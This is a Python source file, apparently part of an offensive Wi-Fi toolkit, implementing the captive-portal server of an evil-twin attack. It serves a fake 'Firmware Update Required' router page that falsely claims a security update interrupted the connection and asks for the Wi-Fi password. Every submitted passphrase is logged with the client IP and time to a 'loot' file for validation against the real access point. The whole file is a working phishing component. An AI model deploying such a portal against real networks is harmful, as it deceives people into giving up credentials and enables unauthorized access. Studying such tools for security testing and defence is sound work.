"""Captive-portal HTTP server for the evil-twin module.

Serves a GENERIC, clearly-templated "router firmware" page (it impersonates no
real brand or ISP) that asks the connected client to re-enter the Wi-Fi
passphrase — the classic demonstration that users can be socially engineered
into disclosing a PSK. Any submission is written to the loot directory.

Runs in a background thread inside Detro; captured values are appended to a
shared list so the caller can validate them against the real AP.
"""
import time
import threading
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from . import config

PAGE = """<!DOCTYPE html><html><head><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>Router Configuration</title><style>
body{font-family:-apple-system,Segoe UI,Roboto,sans-serif;background:#eef1f5;margin:0;color:#1f2933}
.wrap{max-width:420px;margin:40px auto;background:#fff;border-radius:12px;padding:28px 26px;box-shadow:0 6px 24px rgba(0,0,0,.08)}
h1{font-size:19px;margin:0 0 4px}.sub{color:#627085;font-size:13px;margin:0 0 20px}
.note{background:#fff7ed;border:1px solid #fed7aa;color:#9a3412;font-size:12.5px;padding:10px 12px;border-radius:8px;margin-bottom:18px}
label{font-size:13px;font-weight:600;display:block;margin:0 0 6px}
input{width:100%;box-sizing:border-box;padding:11px 12px;border:1px solid #cbd5e1;border-radius:8px;font-size:15px;margin-bottom:16px}
button{width:100%;padding:12px;background:#2563eb;color:#fff;border:0;border-radius:8px;font-size:15px;font-weight:600;cursor:pointer}
.ssid{font-weight:700}.foot{color:#94a3b8;font-size:11px;text-align:center;margin-top:16px}
</style></head><body><div class=wrap>
<h1>Firmware Update Required</h1>
<p class=sub>Network: <span class=ssid>__SSID__</span></p>
<div class=note>⚠ A security update interrupted your connection. Re-enter your
Wi-Fi password to reconnect and finish the update.</div>
<form method=POST action="/submit">
<label>Wi-Fi Password</label>
<input type=password name=psk placeholder="network password" autofocus required>
<button type=submit>Reconnect</button></form>
<p class=foot>Router maintenance portal</p>
</div></body></html>"""

DONE = """<!DOCTYPE html><html><head><meta charset=utf-8><title>Reconnecting</title>
<style>body{font-family:sans-serif;text-align:center;padding:60px;color:#334}</style></head>
<body><h2>Verifying…</h2><p>You can close this page. Your device is reconnecting.</p>
</body></html>"""


def make_handler(ssid, captured):
    class Handler(BaseHTTPRequestHandler):
        def log_message(self, *a):          # silence default stderr logging
            pass

        def _send(self, body, code=200, ctype="text/html"):
            data = body.encode()
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(data)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            self.wfile.write(data)

        def do_GET(self):
            # answer OS captive-portal probes with the portal itself
            self._send(PAGE.replace("__SSID__", ssid))

        def do_POST(self):
            length = int(self.headers.get("Content-Length", 0) or 0)
            raw = self.rfile.read(length).decode(errors="ignore")
            form = urllib.parse.parse_qs(raw)
            psk = (form.get("psk", [""])[0]).strip()
            if psk:
                ip = self.client_address[0]
                captured.append({"psk": psk, "ip": ip, "ts": time.time()})
                _log(ssid, psk, ip)
            self._send(DONE)
    return Handler


def _log(ssid, psk, ip):
    import os
    os.makedirs(config.LOOT_DIR, exist_ok=True)
    with open(config.LOOT_DIR / "portal_creds.log", "a") as f:
        f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')}  ssid={ssid}  "
                f"client={ip}  psk={psk}\n")


class PortalServer:
    def __init__(self, ssid, host="10.0.0.1", port=80):
        self.captured = []
        self.ssid = ssid
        self._srv = ThreadingHTTPServer((host, port),
                                        make_handler(ssid, self.captured))
        self._t = None

    def start(self):
        self._t = threading.Thread(target=self._srv.serve_forever, daemon=True)
        self._t.start()

    def stop(self):
        try:
            self._srv.shutdown()
            self._srv.server_close()
        except Exception:
            pass
